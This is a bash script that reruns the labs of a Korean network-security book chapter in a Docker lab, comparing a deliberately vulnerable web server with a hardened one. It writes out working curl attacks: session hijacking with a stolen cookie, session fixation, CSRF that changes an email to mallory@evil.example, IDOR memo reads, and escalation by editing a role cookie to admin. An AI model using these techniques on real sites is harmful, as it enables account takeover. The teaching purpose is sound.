#!/usr/bin/env bash
# netsec 13장 실험 재실행 스크립트. 원고의 lab 블록 순서대로 @@lab k를 찍는다.
set -euo pipefail
cd "$(dirname "$0")"
C="docker compose -p ns13 -f compose.yaml"
trap '$C down -v >/dev/null 2>&1' EXIT
$C up -d >/dev/null 2>&1
for h in vuln safe; do
  for i in $(seq 1 20); do $C exec -T $h sh -c 'ss -tln | grep -q ":8080 "' 2>/dev/null && break; sleep 1; done
done
for i in $(seq 1 20); do $C exec -T mallory sh -c 'ss -tln | grep -q ":8000 "' 2>/dev/null && break; sleep 1; done

echo "@@lab 1"
$C exec -T alice curl -s -D - -o /dev/null -c /tmp/v.jar -d 'user=alice&password=pw-alice' http://10.77.13.2:8080/login | grep Set-Cookie | sed -E 's/=[A-Za-z0-9_-]{22}/=(무작위 22자)/'
$C exec -T alice curl -s -D - -o /dev/null -c /tmp/s.jar -d 'user=alice&password=pw-alice' http://10.77.13.3:8080/login | grep Set-Cookie | sed -E 's/=[A-Za-z0-9_-]{22}/=(무작위 22자)/'

echo "@@lab 2"
$C exec -T alice sh -c 'grep sid /tmp/v.jar /tmp/s.jar' | sed -E 's/[A-Za-z0-9_-]{22}$/(무작위 22자)/'

echo "@@lab 3"
SID=$($C exec -T alice awk '$6 == "sid" {print $7}' /tmp/v.jar)
$C exec -T mallory curl -s -b "sid=$SID" "http://10.77.13.2:8080/memo?id=1"
SID2=$($C exec -T alice awk '$6 == "sid" {print $7}' /tmp/s.jar)
$C exec -T mallory curl -s -b "sid=$SID2" "http://10.77.13.3:8080/memo?id=1"

echo "@@lab 4"
$C exec -T alice curl -s -b "sid=chosen-by-mallory" -d 'user=alice&password=pw-alice' http://10.77.13.2:8080/login
$C exec -T mallory curl -s -b "sid=chosen-by-mallory" "http://10.77.13.2:8080/memo?id=1"
$C exec -T alice curl -s -b "sid=chosen-by-mallory" -d 'user=alice&password=pw-alice' http://10.77.13.3:8080/login
$C exec -T mallory curl -s -b "sid=chosen-by-mallory" "http://10.77.13.3:8080/memo?id=1"

echo "@@lab 5"
$C exec -T alice curl -s -b /tmp/v.jar -c /tmp/v.jar -X POST http://10.77.13.2:8080/logout
$C exec -T alice curl -s -b /tmp/s.jar -c /tmp/s.jar -X POST http://10.77.13.3:8080/logout
$C exec -T mallory curl -s -b "sid=$SID" "http://10.77.13.2:8080/memo?id=1"
$C exec -T mallory curl -s -b "sid=$SID2" "http://10.77.13.3:8080/memo?id=1"

echo "@@lab 6"
$C exec -T alice curl -s http://10.77.13.5:8000/

echo "@@lab 7"
$C exec -T alice curl -s -o /dev/null -c /tmp/v.jar -d 'user=alice&password=pw-alice' http://10.77.13.2:8080/login
$C exec -T alice curl -s -b /tmp/v.jar -d 'email=mallory@evil.example' http://10.77.13.2:8080/settings
$C exec -T alice curl -s -b /tmp/v.jar http://10.77.13.2:8080/settings

echo "@@lab 8"
$C exec -T alice curl -s -o /dev/null -c /tmp/s.jar -d 'user=alice&password=pw-alice' http://10.77.13.3:8080/login
$C exec -T alice curl -s -b /tmp/s.jar -d 'email=mallory@evil.example' http://10.77.13.3:8080/settings
$C exec -T alice curl -s -b /tmp/s.jar http://10.77.13.3:8080/settings | sed -E 's/value="[A-Za-z0-9_-]{22}"/value="(무작위 22자)"/'

echo "@@lab 9"
T=$($C exec -T alice curl -s -b /tmp/s.jar http://10.77.13.3:8080/settings | grep -o 'name="csrf" value="[^"]*"' | cut -d'"' -f4)
$C exec -T alice curl -s -b /tmp/s.jar -d "csrf=$T" -d 'email=alice@new.example' http://10.77.13.3:8080/settings

echo "@@lab 10"
$C exec -T alice curl -s -b /tmp/v.jar "http://10.77.13.2:8080/memo?id=2"
$C exec -T alice curl -s -b /tmp/s.jar "http://10.77.13.3:8080/memo?id=2"

echo "@@lab 11"
$C exec -T alice curl -s -b /tmp/v.jar http://10.77.13.2:8080/admin
$C exec -T alice sed -i 's/\trole\tuser/\trole\tadmin/' /tmp/v.jar
$C exec -T alice curl -s -b /tmp/v.jar http://10.77.13.2:8080/admin
$C exec -T alice curl -s -b /tmp/s.jar -b role=admin http://10.77.13.3:8080/admin

echo "@@lab 12"
$C logs --no-log-prefix safe | grep 거부 | sed -E 's/ - - \[[^]]*\]//'
